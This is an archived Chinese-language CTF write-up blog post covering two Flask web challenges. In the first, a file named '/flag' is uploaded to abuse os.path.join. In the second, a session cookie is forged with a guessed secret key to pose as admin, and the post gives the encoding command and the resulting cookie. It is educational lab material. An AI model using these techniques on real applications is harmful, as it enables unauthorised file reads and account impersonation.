---
title: Web入门-Python相关
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2024/03/10/Web%E5%85%A5%E9%97%A8-Python%E7%9B%B8%E5%85%B3
published_at: '2024-03-10'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Web
summary: Web入门-Python相关做题[NISACTF 2022]babyuploadFlask题，os.path.join有个漏洞，当某个参数以“/”开头时，前面的参数一律忽略，然后从该参数后面认为是根目录下路径。 上传文件“/flag”，即服务端错误地读取根目录下的“flag”文件。
  [LitCTF 2023]Flag点...
license: 版权归原作者所有
content_hash: sha256:239ac969b8669b749b74499c3a800ee7091f6f24ebbdc47ce040234a946c8131
---

> **原文标题**：Web入门-Python相关
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2024/03/10/Web%E5%85%A5%E9%97%A8-Python%E7%9B%B8%E5%85%B3>
> **发布日期**：2024-03-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 做题

### [NISACTF 2022]babyupload

Flask题，`os.path.join`有个漏洞，当某个参数以“/”开头时，前面的参数一律忽略，然后从该参数后面认为是根目录下路径。

上传文件“/flag”，即服务端错误地读取根目录下的“flag”文件。

### [LitCTF 2023]Flag点击就送！

用Wappalyzer看看，发现为Flask：

```python
from Wappalyzer import Wappalyzer,WebPage
wappalyzer=Wappalyzer.latest()
webpage=WebPage.new_from_url('http://node4.anna.nssctf.cn:28500/flag')
print(wappalyzer.analyze(webpage))
```

看到HTTP请求头Cookie中有个Session，疑似Session伪造。

Flask的Session信息是存贮在客户端的，所以Flask通过一个secret_key防止Session被篡改的。

使用flask_session_cookie_manager3生成，尝试key为LitCTF。

```bash
flask-session-cookie-manager encode -s 'LitCTF' -t '{"name":"admin"}'
```

即Cookie请求头改为：

```
session=eyJuYW1lIjoiYWRtaW4ifQ.ZfVaAQ.NDhAhQ-c8lZZPy-2W0l47FRZyP8
```
